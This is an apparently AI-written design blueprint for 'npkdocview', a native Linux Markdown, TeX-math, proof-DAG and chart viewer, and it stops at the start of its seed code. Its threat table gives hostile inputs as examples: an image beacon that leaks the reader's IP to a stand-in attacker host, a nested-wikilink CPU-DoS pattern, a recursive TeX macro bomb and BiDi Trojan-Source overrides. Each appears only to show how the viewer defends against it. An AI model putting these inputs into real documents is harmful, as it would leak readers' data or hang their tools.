Model: Neon
Date: 2026-12-27
Project: `npkdocview` (Linux-Native `O(N)` CommonMark/GFM Document Engine, OpenType 1.9.1 `MATH` Typesetter, Interactive `npkprove` Sugiyama Proof-DAG Explorer & `1M`-Point `LTTB`/`M4` Scientific Plotter in Nitpick)
Target Repository: `https://github.com/shaglama/npkdocview` (initial commit `44b2d8c543f710c2fb505d1315c0097dc992e4af`, `Apache-2.0`)
Platform Scope: **100% Linux-Focused** (Zero Windows/macOS shims; zero WebView/Chromium/JavaScript engine; 100% native `npkrender-gui` Slug GPU + `npkrender-fb` SIMD rendering)
Companion Repositories: `npktext-bidi` (`389a115`), `npktext-shape` (`c7bd6c3`), `npkimg` (`91ed846`), `npksvg` (`2afffbb`), `npkvideo` (`bcd6a8d`), `npkrender-gui` (`c3dab1e`), `npkbus` (`b0e6b5c`), `npkgui` (`80aed38`)
Mandate: `safety > correctness > performance > all else` (`100% --extra-picky=no-wildx`, zero C/C++ browser or TeX dependencies, linear-time `O(N)` CommonMark 0.31.2 `RUSTSEC-2026-0433`-immune parser, `Q26.6` OpenType `MATH`, Brandes-Köpf DAG layout, Z3/`npkprove` + NIKOS `SAFE`)

# `npkdocview` Master Architecture & Parallel Implementation Blueprint

## 1. Executive Mandate & Zero-WebView Native Rich-Document Architecture

**`shaglama/npkdocview`** (`NPKDocview -- Docview Library In Nitpick`, initial commit `44b2d8c543f710c2fb505d1315c0097dc992e4af`) is Nitpick's **Linux-native, zero-WebView rich technical document, mathematical specification, formal proof-DAG, and scientific chart viewer**.

Modern developer tools routinely embed `200+ MiB` of Chromium / WebKitGTK just to render Markdown hover tooltips, $O(N \log N)$ math formulas, Mermaid architecture graphs, and profiler flame/line charts—importing continuous V8/DOM/CSS CVE churn, `100+ MiB` per-pane RAM overhead, and zero deterministic verification. `npkdocview` replaces the entire embedded browser stack with a **100% `--extra-picky=no-wildx` pure-Nitpick document & visualization engine** that renders natively at **`120 Hz`** through `npkrender-gui` (crisp Slug 2026 GPU Bézier glyphs/curves on `npkvulkan` and `4xN` SIMD strips on `npkrender-fb`):

1. **`O(N)` Linear-Time CommonMark `0.31.2` + GitHub-Flavored Markdown (`GFM`) Engine (`src/markdown/*`)**:
   - Strict two-pass block + §6.2 modulus-3 delimiter-stack inline parser ([CommonMark 0.31.2](https://spec.commonmark.org/current/)) with **zero backtracking regexes**, bounded bracket/wikilink depth (`<= 32`, immune to the Oct 2026 `pulldown-cmark` **`RUSTSEC-2026-0433`** quadratic nested-wikilink CPU DoS, [RustSec](https://rustsec.org/advisories/RUSTSEC-2026-0433.html)), zero HTML `<script>` execution, zero unsolicited remote `http(s)://` beacon fetches, and `HL4` **`CVE-2021-42574` Trojan-Source** BiDi control badges inside fenced code blocks!
2. **Pure-Nitpick TeX Math & OpenType 1.9.1 `MATH` (`0x4D415448`) Typesetter (`src/math/*`)**:
   - Parses inline `$...$` and display `$$...$$` TeX math into Knuth box/atom trees (`Ord`, `Op`, `Bin`, `Rel`, `Open`, `Close`, `Punct`, `Inner`, `Rad`, `Frac`, `Acc`, `Matrix`) and lays them out in deterministic **`Q26.6` fixed-point** directly from the font's OpenType 1.9.1 `MATH` table (`MathConstants`, `MathGlyphInfo` 4-corner staircase kerning, `MathVariants` discrete sizes + `GlyphAssembly` extenders, and `'ssty'`/`'flac'`/`'dtls'` GSUB features via `npktext-shape`, [OpenType MATH Spec](https://learn.microsoft.com/en-us/typography/opentype/spec/math))!
3. **Interactive `npkprove` / NIKOS Proof-DAG & Architecture Diagram Engine (`src/dag_charts/sugiyama_bk.npk`)**:
   - Native 4-pass **Sugiyama** layered graph layout ([Gansner et al. 1993](https://citeseerx.ist.psu.edu/viewdoc/download?repid=rep1&type=pdf&doi=10.1.1.359.9872)) with **Brandes-Köpf `O(|V| + |E|)` 4-direction balanced coordinate assignment** (GD 2001, including Type-1 conflict marking, [Brandes & Köpf](https://www.boriskoepf.de/papers/gd01a.pdf), with the two horizontal-compaction corrections of the 2020 [erratum](https://arxiv.org/abs/2008.01252))—rendering interactive ```` ```npkdag ```` / ```` ```mermaid ```` flowcharts and live `npkprove` SMT proof trees / NIKOS CFG obligation graphs with sub-proof folding and 1-click jump to `CodeEditorAnvil`!
4. **`1,000,000`-Point `120 Hz` Scientific & Profiler Plotter (`src/dag_charts/lttb_m4_plot.npk`)**:
   - Combines **`O(N)` LTTB (Largest-Triangle-Three-Buckets)** (`lttb_double_area_q6`, [Steinarsson 2013](https://rajnandan.com/posts/largest-triangle-three-buckets-downsampling/)) for perceptual trend lines with **`O(N)` `M4` (`first`, `last`, `min`, `max` per pixel column)** envelope preservation so **not a single 1-sample latency, memory, or audio peak is ever hidden by aliasing**!
5. **Fenwick-Tree (`BIT`) Virtualized `50,000`-Block Viewport (`src/layout_view/*`)**:
   - Incremental block-hash diffing + `O(\log B)` Fenwick-tree prefix-height lookup scrolls `50,000`-line specifications (such as the 22 Nitpick blueprints, repeated to that length) in `< 0.5 ms` per frame with cross-block text selection, instant outline search, embedded `npksvg`/`npkimg`/`npkvideo` media blocks, and `npkbus` AT-SPI2 `Role.DocumentWeb` + `Role.Math` screen-reader trees.

## 2. Adversarial Document Threats Defeated & Algorithmic Guarantees

| Threat / Bottleneck | Affected Ecosystem | Failure Mechanism | How `npkdocview` Eliminates It by Construction |
| :--- | :--- | :--- | :--- |
| **`RUSTSEC-2026-0433`** *(Oct 2026)* | `pulldown-cmark` `0.13.0..0.13.5` (`ENABLE_WIKILINKS`) | Nested image wikilinks (`![[![[...]]]]`): every enclosing opener stays live and rescans its whole body when it closes, $O(N^2)$ in nesting depth ([RustSec](https://rustsec.org/advisories/RUSTSEC-2026-0433.html)). | `cmark_inline.npk` caps open link/wikilink delimiter stack depth to `32`, so a body is rescanned at most `32` times, and uses the CommonMark `openers_bottom[type][closer_can_open][closer_len % 3]` pointers (`O(N)` worst-case!). |
| **Catastrophic Regex Emphasis DoS** | Regex-based Markdown parsers | Crafted `*a*a*a..._` strings trigger exponential $O(2^N)$ backtracking. | Zero regexes anywhere in `npkdocview`; `cmark_delims_can_match` evaluates the CommonMark Rule-of-3 in `O(1)` integer arithmetic. |
| **Remote Image / CSS Exfiltration Beacons** | WebView / Electron Markdown previews | Opening an untrusted `README.md` auto-fetches `![](https://attacker.tld/leak?ip=...)`. | **Strictly offline-by-default**: only workspace-relative `npkimg`/`npksvg` assets load automatically, opened with `openat2` (`437`) and `RESOLVE_BENEATH \| RESOLVE_NO_SYMLINKS` (`O_NOFOLLOW` alone checks only the last path component); remote URLs require explicit user opt-in! |
| **`CVE-2021-42574` Trojan-Source Code Blocks** | Unfiltered syntax highlighters | BiDi overrides (`RLO`/`LRI`) inside fenced code disguise malicious logic as comments. | Fenced code blocks invoke `npktext-bidi`'s `HL4` source-code profile and render explicit high-contrast `<RLO>` pill badges on every BiDi control scalar! |
| **Unbounded TeX Macro / Stretch DoS** | TeX engines (`\def\a{\a\a}`) & naive glyph assemblers | Recursive macro expansion loops or `\left(` spanning `10^9` pixels exhausts RAM. | Zero Turing-complete `\def`/`\csname` macro loop (`<= 64` non-recursive notation aliases max), math AST depth `<= 64`, and `ot_math_extender_cycles_q6` hard-capped at `<= 256` extender cycles! |
| **Sugiyama Crossing / Coordinate Blowup** | Unbounded Mermaid/DOT viewers | Dense 50,000-edge cyclic graphs stall UI threads for seconds. | Node/edge budgets (`<= 4,096` nodes, `<= 16,384` edges per interactive diagram), bounded 24-sweep crossing pass, and strict `O(\|V\| + \|E\|)` Brandes-Köpf horizontal alignment. |
| **Downsampling Spike Erasure** | Stride-`k` (`data[i * k]`) plotters | Taking every $k$-th sample completely hides narrow XRUN / latency / voltage spikes. | `M4` mode emits exact `(first, min, max, last)` vertical envelopes per pixel column alongside `LTTB` trend curves (`0` missed extrema!). |

## 3. OpenType 1.9.1 `MATH` (`Q26.6`), Brandes-Köpf DAG & Virtualized Viewport Mechanics

### 3.1 `Q26.6` Fixed-Point OpenType 1.9.1 `MATH` Box Model

Every math dimension is computed in **`Q26.6` subpixel units (`1 px == 64 units`)** so layout is 100% deterministic across `-O0`/`-O2` and immune to float rounding jitter:
- **8 TeX Math Styles (`D, D', T, T', S, S', SS, SS'`)**: Transitions follow Knuth's exact cramped/script promotion matrix (`Frac(D) -> (T, T')`, `Sup(T) -> S`, `Sub(T) -> S'`), querying OpenType `'ssty = 1'` (`S/S'`) and `'ssty = 2'` (`SS/SS'`) glyph alternates before scaling by `scriptPercentScaleDown` / `scriptScriptPercentScaleDown`.
- **Fractions, Radicals & Large Operators**:
  - Generalized fractions align the bar center at `MathConstants.axisHeight` with `fractionRuleThickness`, ensuring numerator/denominator clearances `>= fractionNumeratorGapMin` / `fractionDenominatorGapMin` (`fractionNumDisplayStyleGapMin` / `fractionDenomDisplayStyleGapMin` in display style). `\binom` has no bar and uses the `stackTopShiftUp` / `stackBottomShiftDown` / `stackGapMin` constants (and their `DisplayStyle` forms) instead.
  - Radicals (`\sqrt[n]{x}`) select the smallest surd glyph covering `height(x) + depth(x) + radicalVerticalGap + radicalRuleThickness` (`radicalDisplayStyleVerticalGap` in display style) via `MathVariants.vertGlyphConstructionOffsets` (or assemble `bottom + N * extender + top` via `ot_math_extender_cycles_q6` respecting `minConnectorOverlap`), draw the vinculum bar of exact thickness `radicalRuleThickness`, and tuck degree $n$ by `radicalDegreeBottomRaisePercent`.
  - Scripts & Accents apply `MathItalicsCorrectionInfo` ($f^2$ superscript shift, integral lower-limit pullback), 4-corner `MathKernInfo` height-indexed kerning, and `MathTopAccentAttachment` horizontal centering (`\hat{A}`, `\tilde{\psi}`, plus `'dtls'` dotless $\hat{\imath}, \hat{\jmath}$).

### 3.2 4-Pass Sugiyama + Brandes-Köpf (`npkprove` / NIKOS Proof-DAG Engine)

```
Pass 1: Greedy Cycle Removal      -> Reverses a small feedback-arc set (marked dashed/back-edge) -> strict DAG
Pass 2: Longest-Path + Tight Rank -> Assigns integer layer y_rank; splits edges spanning >1 rank into virtual bend nodes
Pass 3: 24-Sweep Barycenter       -> Alternates top-down / bottom-up median & adjacent-transpose crossing reduction
Pass 4: Brandes-Kopf O(|V|+|E|)   -> Marks Type-1 inner-segment conflicts -> 4 vertical alignments (UL, UR, DL, DR)
                                     -> Horizontal block compaction (2020 erratum: align whole block, no double shift,
                                        class offsets accumulated after placement) -> Average of the 2 median x-coordinates!
```

Each `ProofDagNode` carries structured `nitpick-ide` metadata (`obligation_id`, `verdict: Safe | Warning | Counterexample | Unreachable`, `domain_summary`, `source_file`, `line_1based`, `col_1based`), coloring verified nodes emerald, unreachable dead-branches slate, and counterexamples amber/crimson with 1-click source navigation!

## 4. Repository Layout & Frozen 12-Port Contract (`PORT-DOC-01..12`)

Aligning directly with `LICENSE`, `README.md`, `research/`, `roadmap/`, and `src/` in `shaglama/npkdocview` (`44b2d8c`):

```
npkdocview/
├── LICENSE                                  # Existing Apache-2.0
├── README.md                                # Linear-time CommonMark/GFM, OpenType MATH, Proof-DAG & 1M-point LTTB/M4 guide
├── nitpick.toml                             # Pure Nitpick (--extra-picky=no-wildx); links npktext-*, npkimg, npksvg, npkvideo, npkrender-gui, npkbus, npkgui
├── research/
│   └── NPKDOCVIEW-MASTER-BLUEPRINT.md       # This master blueprint
├── roadmap/
│   └── MILESTONES.md                        # Track A..F parallel execution checklist & performance/security gates
├── scripts/
│   ├── build.sh                             # npkc --extra-picky=no-wildx builder (libnpkdocview + standalone npkdocview-app)
│   ├── verify_seed.sh                       # Phase-0 seed -O0/-O2 parity + NIKOS SAFE gate
│   ├── verify_nikos_all.sh                  # NIKOS & npkprove gate across all 12 ports
│   └── run_headless_docview_ci.sh           # CommonMark 0.31.2 spec suite, OpenType MATH golden, 4k-node DAG & 1M-pt plot CI
├── src/
│   ├── bin/
│   │   └── npkdocview_app.npk               # WP-DOC-24: Standalone npkdocview-app viewer
│   ├── contracts/
│   │   ├── doc_ast.npk                      # PORT-DOC-01: BlockNode, InlineSpan, GfmAlertKind, CodeLang, SourceSpan, DocLimits, EDoc*
│   │   └── math_dag_types.npk               # PORT-DOC-02: MathAtom, TeXStyle8, MathBoxQ6, DagGraph, ProofVerdict, TimeSeriesView
│   ├── markdown/
│   │   ├── cmark_block_gfm.npk              # PORT-DOC-03: CommonMark 0.31.2 Phase-1 open-block tree + GFM tables, task lists, footnotes & alerts
│   │   ├── cmark_inline_mod3.npk            # PORT-DOC-04: O(N) §6.2 modulus-3 delimiter stack (cmark_delims_can_match, <=32 link cap vs RUSTSEC-2026-0433)
│   │   ├── block_hash_differ.npk            # WP-DOC-05: Incremental block-hash differ for the live preview
│   │   └── code_highlighter_hl4.npk         # PORT-DOC-05: Zero-regex Nitpick/C/Rust/JSON/TOML/Shell lexer + HL4 CVE-2021-42574 Trojan-Source badges
│   ├── math/
│   │   ├── tex_math_parser.npk              # PORT-DOC-06: Bounded (<=64 depth) TeX math lexer/parser (\frac, \sqrt, \sum, \left..\right, matrices, accents)
│   │   ├── ot_math_table.npk                # PORT-DOC-07: Zero-copy OpenType 1.9.1 'MATH' (0x4D415448) reader (MathConstants, 4-corner Kern, Variants/Assembly)
│   │   ├── math_display_list.npk            # WP-DOC-12: Glyph & rule display-list emitter, synthetic fallback without MATH
│   │   └── math_box_layout_q6.npk           # PORT-DOC-08: Deterministic Q26.6 Knuth/OpenType math box solver + ot_math_extender_cycles_q6 + Slug/FB emitter
│   ├── dag_charts/
│   │   ├── sugiyama_bk.npk                  # PORT-DOC-09: 4-pass Sugiyama + Brandes-Kopf O(|V|+|E|) layout for npkprove/NIKOS Proof-DAGs & Mermaid blocks
│   │   ├── dag_loader.npk                   # PORT-DOC-09: parse_fenced_mermaid_or_npkdag & npkprove graph loader
│   │   ├── chart_dag_view.npk               # WP-DOC-17: Interactive chart & Proof-DAG pan/zoom/tooltip renderer
│   │   └── lttb_m4_plot.npk                 # PORT-DOC-10: 1,000,000-point Q26.6 LTTB (lttb_double_area_q6) + M4 spike-preserving scientific chart engine
│   └── layout_view/
│       ├── virtual_doc_layout.npk           # PORT-DOC-11: Incremental block-hash differ, GFM auto-table sizer, BiDi paragraph wrapper & Fenwick-tree scroll index
│       ├── paragraph_wrap.npk               # WP-DOC-18: BiDi paragraph + inline math/code line wrapper
│       ├── table_callout_layout.npk         # WP-DOC-19: GFM table auto-sizer & callout cards
│       ├── media_embeds.npk                 # WP-DOC-20: openat2-confined npksvg/npkimg/npkvideo embeds
│       ├── themes_export.npk                # WP-DOC-22: Editorial themes & print/SVG export
│       ├── selection_find.npk               # WP-DOC-23: Cross-block selection, copy formats & find-in-doc
│       ├── docview_a11y.npk                 # WP-DOC-25: AT-SPI2 document, table & spoken-math tree
│       └── docview_anvil.npk                # PORT-DOC-12: npkgui DocViewAnvil widget (cross-block selection, outline jump, media embeds & AT-SPI2 Role.Math/Doc)
└── tests/
    ├── test_cmark_0312_and_dos_caps.npk     # CommonMark 0.31.2 conformance + 10,000-deep ![[ ]] RUSTSEC-2026-0433 O(N) timing proof
    ├── test_ot_math_layout_golden.npk       # Nested fractions, stretchy integrals/matrices, 4-corner math kerning & -O0 == -O2 Q26.6 parity
    ├── test_sugiyama_bk_and_1m_lttb.npk     # 2,000-node npkprove DAG layout (<8 ms) & 1,000,000-point M4 single-sample spike preservation proof
    └── test_virtual_scroll_50k_blocks.npk   # Renders & scrolls the 22 Nitpick blueprints repeated to 50,000 blocks (<0.5 ms/frame) + GPU->FB failover!
```

| Port ID | Module Path | Exported Contracts | Consumers |
| :--- | :--- | :--- | :--- |
| **`PORT-DOC-01`** | `src/contracts/doc_ast.npk` | `DocumentAst`, `BlockNode`, `InlineSpan`, `GfmAlertKind`, `DocLimits`, `EDoc*` | All `npkdocview` modules, `nitpick-ide` |
| **`PORT-DOC-02`** | `src/contracts/math_dag_types.npk` | `MathAtom`, `TeXStyle8`, `MathBoxQ6`, `DagGraph`, `ProofDagNode`, `ChartSeries` | `PORT-DOC-06..12`, `npkprove` UI |
| **`PORT-DOC-03`** | `src/markdown/cmark_block_gfm.npk` | `parse_markdown_blocks`, `IncrementalBlockDiffer` (CommonMark `0.31.2` + GFM) | `PORT-DOC-11`, `PORT-DOC-12` |
| **`PORT-DOC-04`** | `src/markdown/cmark_inline_mod3.npk` | `cmark_delims_can_match`, `parse_inlines_linear` (`O(N)`, `<= 32` bracket cap) | `PORT-DOC-03`, `PORT-DOC-11` |
| **`PORT-DOC-05`** | `src/markdown/code_highlighter_hl4.npk` | `highlight_fenced_code` (Nitpick-first syntax tokens + `HL4` Trojan-Source pills) | `PORT-DOC-11`, `PORT-DOC-12` |
| **`PORT-DOC-06`** | `src/math/tex_math_parser.npk` | `parse_tex_math` (`$...$`, `$$...$$`, bounded depth `<= 64`, zero Turing macros) | `PORT-DOC-08`, `PORT-DOC-11` |
| **`PORT-DOC-07`** | `src/math/ot_math_table.npk` | `OtMathTable` (`0x4D415448` `MathConstants`, `MathGlyphInfo`, `MathVariants`) | `PORT-DOC-08` |
| **`PORT-DOC-08`** | `src/math/math_box_layout_q6.npk` | `ot_math_extender_cycles_q6`, `layout_math_box_q6`, `emit_math_display_list` | `PORT-DOC-11`, `PORT-DOC-12` |
| **`PORT-DOC-09`** | `src/dag_charts/sugiyama_bk.npk`, `src/dag_charts/dag_loader.npk` | `layout_dag_sugiyama_bk`, `parse_fenced_mermaid_or_npkdag` | `PORT-DOC-11`, `PORT-DOC-12`, `nitpick-ide` |
| **`PORT-DOC-10`** | `src/dag_charts/lttb_m4_plot.npk` | `lttb_double_area_q6`, `downsample_lttb_q6`, `downsample_m4_envelope_q6`, `render_plot` | `PORT-DOC-12`, `nitpick-ide` profiler |
| **`PORT-DOC-11`** | `src/layout_view/virtual_doc_layout.npk` | `VirtualDocLayout` (Fenwick-tree height index, GFM table solver, media slots) | `PORT-DOC-12` |
| **`PORT-DOC-12`** | `src/layout_view/docview_anvil.npk` | `DocViewAnvil` (`npkgui` widget), `ProofDagInspectorAnvil`, `npkdocview-app` | `npkgui`, `nitpick-ide`, desktop users |

## 5. Parallel 28-Work-Package Execution Matrix (`WP-DOC-01..28`, 6 Concurrent Tracks)

- **Track A (`WP-DOC-01..06`) — AST Contracts, `O(N)` CommonMark `0.31.2` + GFM Parser & `HL4` Nitpick Syntax Highlighter**
- **Track B (`WP-DOC-07..12`) — TeX Math Parser & `Q26.6` OpenType 1.9.1 `MATH` (`0x4D415448`) Typesetter**
- **Track C (`WP-DOC-13..17`) — 4-Pass Sugiyama + Brandes-Köpf `npkprove` Proof-DAG & `1M`-Point `LTTB`/`M4` Plotter**
- **Track D (`WP-DOC-18..22`) — Fenwick-Tree Virtualized Layout, GFM Table Solver & Inline `npksvg`/`npkimg`/`npkvideo` Media**
- **Track E (`WP-DOC-23..25`) — `DocViewAnvil` Widget, Cross-Block Selection, Outline Search & `npkbus` AT-SPI2 Math/Doc Tree**
- **Track F (`WP-DOC-26..28`) — NIKOS / `npkprove` Soundness Proofs, `RUSTSEC-2026-0433` Fuzz Suite & Headless Golden CI**

A WP writes only the files its row names, plus a unit test of its own at `tests/unit/<WP ID>.npk`. Where rows share a file (`part 1`, `part 2`, ...), each part depends on the one before it, so two of them never run at the same time.

| WP ID | Track | Work Package Title | Exclusive Writable File(s) | Primary Deliverables | Prerequisites | Verification Gate |
| :--- | :---: | :--- | :--- | :--- | :--- | :--- |
| **`WP-DOC-01`** | A | Skeleton Init & AST Contracts (`PORT-DOC-01`, `02`) | `nitpick.toml`, `scripts/build.sh`, `scripts/verify_seed.sh`, `src/contracts/doc_ast.npk`, `src/contracts/math_dag_types.npk` | `nitpick.toml`, `doc_ast.npk`, `math_dag_types.npk` | Repo `44b2d8c` | `AT-DOC-01` |
| **`WP-DOC-02`** | A | CommonMark `0.31.2` Phase-1 Open-Block Container & Leaf Parser | `src/markdown/cmark_block_gfm.npk` (part 1) | ATX/Setext headings, blockquotes, tight/loose lists, thematic breaks, indented & fenced code (`<= 32` depth) | `WP-DOC-01` | `AT-DOC-02` |
| **`WP-DOC-03`** | A | GFM Extensions: Pipe Tables, Task Lists, Footnotes & `[!NOTE]` Alerts (`PORT-DOC-03`) | `src/markdown/cmark_block_gfm.npk` (part 2) | Column-aligned GFM pipe tables, clickable `[x]` checkboxes, `[!NOTE]..[!CAUTION]` callout cards, offline-only link policy | `WP-DOC-02` | `AT-DOC-02`, `AT-DOC-04` |
| **`WP-DOC-04`** | A | `O(N)` §6.2 Modulus-3 Inline Emphasis & `RUSTSEC-2026-0433` Guard (`PORT-DOC-04`) | `src/markdown/cmark_inline_mod3.npk` | `cmark_delims_can_match`, `openers_bottom[type][closer_can_open][closer_len % 3]`, `<= 32` link/wikilink bracket cap, autolinks, code spans | `WP-DOC-01` | `AT-DOC-03` |
| **`WP-DOC-05`** | A | Incremental Block-Hash Differ for Live `120 Hz` Markdown Preview | `src/markdown/block_hash_differ.npk` | `XXH3`/`FNV1a` paragraph chunk fingerprinting re-parsing only edited blocks during live typing in `nitpick-ide` | `WP-DOC-03`, `WP-DOC-04` | `AT-DOC-05` |
| **`WP-DOC-06`** | A | Zero-Regex Nitpick-First Code Highlighter & `HL4` Trojan-Source Guard (`PORT-DOC-05`) | `src/markdown/code_highlighter_hl4.npk` | Deterministic DFA tokenizer (`Nitpick`, `C`, `Rust`, `JSON`, `TOML`, `Bash`) + `CVE-2021-42574` BiDi control badges | `WP-DOC-01` | `AT-DOC-06` |
| **`WP-DOC-07`** | B | Bounded TeX Math Lexer & Atom Parser (`PORT-DOC-06`) | `src/math/tex_math_parser.npk` | `$...$` / `$$...$$`, `\frac`, `\binom`, `\sqrt[n]`, `\sum`/`\int` limits, `\left..\right`, `\begin{pmatrix/cases}`, `600+` symbol LUT | `WP-DOC-01` | `AT-DOC-07` |
| **`WP-DOC-08`** | B | Zero-Copy OpenType 1.9.1 `MATH` (`0x4D415448`) Table Parser (`PORT-DOC-07`) | `src/math/ot_math_table.npk` (part 1) | Bounds-checked `MathConstants`, `MathGlyphInfo` (`ItalicsCorrection`, `TopAccent`, 4-corner `MathKern`), `MathVariants` | `WP-DOC-01` | `AT-DOC-08` |
| **`WP-DOC-09`** | B | `'math'` Script & `'ssty'` / `'flac'` / `'dtls'` GSUB Shaping Bridge | `src/math/ot_math_table.npk` (part 2) | Queries optical script-size (`ssty=1,2`), flattened-accent (`flac`), and dotless (`dtls`) glyphs via `npktext-shape` | `WP-DOC-08` | `AT-DOC-08` |
| **`WP-DOC-10`** | B | `Q26.6` Knuth/OpenType Box Solver: Fractions, Radicals & Scripts | `src/math/math_box_layout_q6.npk` (part 1) | Axis-aligned fractions, surd + vinculum assembly, 4-corner staircase subscript/superscript kerning & limit stacking | `WP-DOC-07`, `WP-DOC-09` | `AT-DOC-09` |
| **`WP-DOC-11`** | B | Stretchy Delimiters, `GlyphAssembly` (`ot_math_extender_cycles_q6`) & Matrices (`PORT-DOC-08`) | `src/math/math_box_layout_q6.npk` (part 2) | Discrete variant lookup -> multi-piece extender overlap solver (`<= 256` cycles) + aligned `matrix`/`cases` grids | `WP-DOC-10` | `AT-DOC-09`, `AT-DOC-10` |
| **`WP-DOC-12`** | B | Resolution-Independent Math Display-List Emitter (`npkvulkan` Slug + `npkrender-fb`) | `src/math/math_display_list.npk`, `tests/test_ot_math_layout_golden.npk` | Emits crisp vector glyph & rule commands (`25%..800%` lossless zoom) + synthetic math fallback when font lacks `MATH` | `WP-DOC-11` | `AT-DOC-10` |
| **`WP-DOC-13`** | C | Fenced ```` ```npkdag ```` / ```` ```mermaid ```` Subset Parser & `npkprove` JSON/Binary Loader | `src/dag_charts/dag_loader.npk` | Parses flowcharts/DAGs and live `npkprove` / NIKOS obligation proof graphs (`<= 4,096` nodes, `<= 16,384` edges) | `WP-DOC-01` | `AT-DOC-11` |
| **`WP-DOC-14`** | C | Sugiyama Passes 1–3: Greedy Cycle Breaker, Tight Ranker & 24-Sweep Barycenter | `src/dag_charts/sugiyama_bk.npk` (part 1) | Feedback-arc reversal, virtual dummy bend nodes (at most `65,536`: an edge spanning `k` ranks needs `k - 1`, so a graph inside the node and edge budgets could otherwise ask for tens of millions; past the cap long edges are drawn straight without bend nodes), and median + adjacent-transpose crossing minimization | `WP-DOC-13` | `AT-DOC-11` |
| **`WP-DOC-15`** | C | Sugiyama Pass 4: Brandes-Köpf `O(\|V\|+\|E\|)` Alignment & Edge Router (`PORT-DOC-09`) | `src/dag_charts/sugiyama_bk.npk` (part 2) | Type-1 conflict marking, compaction as corrected by the 2020 erratum, 4-direction (`UL/UR/DL/DR`) balanced median x-coords & cubic Bézier / orthogonal splines | `WP-DOC-14` | `AT-DOC-12` |
| **`WP-DOC-16`** | C | `O(N)` `Q26.6` `LTTB` & `M4` (`first/min/max/last`) Downsamplers (`PORT-DOC-10`) | `src/dag_charts/lttb_m4_plot.npk` | `lttb_double_area_q6` perceptual reducer + spike-preserving `M4` envelope reducer handling `1,000,000` points in `< 3 ms` | `WP-DOC-01` | `AT-DOC-13` |
| **`WP-DOC-17`** | C | Interactive Scientific Chart & `npkprove` Proof-DAG Pan/Zoom/Tooltip Renderer | `src/dag_charts/chart_dag_view.npk`, `tests/test_sugiyama_bk_and_1m_lttb.npk` | Crosshair value readout, wheel-zoom into `1M`-point time series, collapsible sub-proofs & 1-click obligation jump | `WP-DOC-15`, `WP-DOC-16` | `AT-DOC-12`, `AT-DOC-13` |
| **`WP-DOC-18`** | D | BiDi-Aware Paragraph + Inline Math/Code Line Wrapper | `src/layout_view/paragraph_wrap.npk` | Integrates `npktext-bidi` UAX #9 + `npktext-shape` runs with inline `MathBoxQ6` ascent/descent struts | `WP-DOC-04`, `WP-DOC-11` | `AT-DOC-14` |
| **`WP-DOC-19`** | D | Two-Pass `Q26.6` Auto-Sizing GFM Table & Callout Card Layout | `src/layout_view/table_callout_layout.npk` | Min-content / max-content column width solver, sticky headers, horizontal overflow pan & semantic alert borders | `WP-DOC-03`, `WP-DOC-18` | `AT-DOC-14` |
| **`WP-DOC-20`** | D | Confined Local Media Embeds (`npksvg`, `npkimg`, `npkvideo`) | `src/layout_view/media_embeds.npk` | Zero-fetch workspace-confined (`openat2` `RESOLVE_BENEATH \| RESOLVE_NO_SYMLINKS`) vector diagrams (`npksvg`), rasters (`npkimg`) & replay clips (`npkvideo`) | `WP-DOC-03` | `AT-DOC-04`, `AT-DOC-15` |
| **`WP-DOC-21`** | D | Fenwick-Tree (`BIT`) `50,000`-Block Virtualized Viewport Index (`PORT-DOC-11`) | `src/layout_view/virtual_doc_layout.npk` | `O(\log B)` scroll-offset -> visible block range lookup & `O(\log B)` dynamic block-resize height updates | `WP-DOC-18`, `WP-DOC-19`, `WP-DOC-20` | `AT-DOC-16` |
| **`WP-DOC-22`** | D | Semantic Light/Dark/High-Contrast Editorial Themes & Print/SVG Export | `src/layout_view/themes_export.npk` | Synchronized with `npkbus` XDG `color-scheme` + `npksvg` `currentColor` icon recoloring & vector page export | `WP-DOC-21` | `AT-DOC-15` |
| **`WP-DOC-23`** | E | Cross-Block Rich Selection (`Copy Plain / Copy Markdown / Copy TeX`) & Find-in-Doc | `src/layout_view/selection_find.npk` | Seamless mouse/keyboard selection spanning prose, GFM table cells, code blocks, and math (`Copy TeX` source!) | `WP-DOC-21` | `AT-DOC-17` |
| **`WP-DOC-24`** | E | `DocViewAnvil`, `ProofDagInspectorAnvil` & Outline Sidebar (`PORT-DOC-12`) | `src/layout_view/docview_anvil.npk`, `src/bin/npkdocview_app.npk`, `tests/test_virtual_scroll_50k_blocks.npk` | Embeddable `npkgui` widgets for `nitpick-ide` hover/preview/proof panes + standalone `npkdocview-app` Linux viewer | `WP-DOC-05`, `WP-DOC-17`, `WP-DOC-23` | `AT-DOC-18`, `AT-DOC-20` |
| **`WP-DOC-25`** | E | `npkbus` AT-SPI2 `Role.DocumentWeb`, `Role.Table` & Spoken `Role.Math` Tree | `src/layout_view/docview_a11y.npk` | Exposes headings, links, table headers, and linearized spoken math descriptions to Linux `Orca` via `npkbus` | `WP-DOC-24` | `AT-DOC-19` |
| **`WP-DOC-26`** | F | NIKOS & `npkprove` Formal Soundness Gate Across All 12 Ports | `scripts/verify_nikos_all.sh` | `SROA -> ikos-pp -> ikos-analyzer` `0` errors / `0` warnings across CommonMark, OpenType `MATH`, Sugiyama & `LTTB`/`M4` | `WP-DOC-01..25` | `AT-DOC-21` |
| **`WP-DOC-27`** | F | `100,000`-Document Adversarial Fuzz & `-O0 == -O2` Layout Determinism Suite | `tests/test_cmark_0312_and_dos_caps.npk` | Nested-bracket/table/TeX/DAG fuzzer (`0` panics, strict `O(N)` scaling) + bit-exact `Q26.6` `-O0 == -O2` box coordinates | `WP-DOC-26` | `AT-DOC-03`, `AT-DOC-21` |
| **`WP-DOC-28`** | F | Release Packaging, `nitpick-ide` Guide & `run_headless_docview_ci.sh` Gate | `README.md`, `roadmap/MILESTONES.md`, `scripts/run_headless_docview_ci.sh` | Complete `README.md`, `roadmap/MILESTONES.md`, and 1-command headless Linux CI runner | `WP-DOC-27` | `AT-DOC-22` |

## 6. Verbatim Live-Verified Phase-0 Seed (`src/seed/npkdocview_seed.npk`)

Compiled directly with live `npkc --extra-picky=no-wildx` (`3f8b455` and `2ab8d2c`, static zero-libc Linux ELF `-O0` exit `0` == `-O2` exit `0`) and is NIKOS-clean (`SROA -> ikos-pp -> ikos-analyzer`: **`70` checks: `42` ok, `28` unreachable, `0` errors, `0` warnings**). This covers the calls the harness makes with fixed arguments, not every input, and NIKOS does not model Nitpick traps such as `IntOverflow`; discharge `npkc --obligations` for those.

```nitpick
// Phase-0 Executable Seed & NIKOS Formal Soundness Harness for npkdocview (shaglama/npkdocview).
mod:npkdocview_seed;

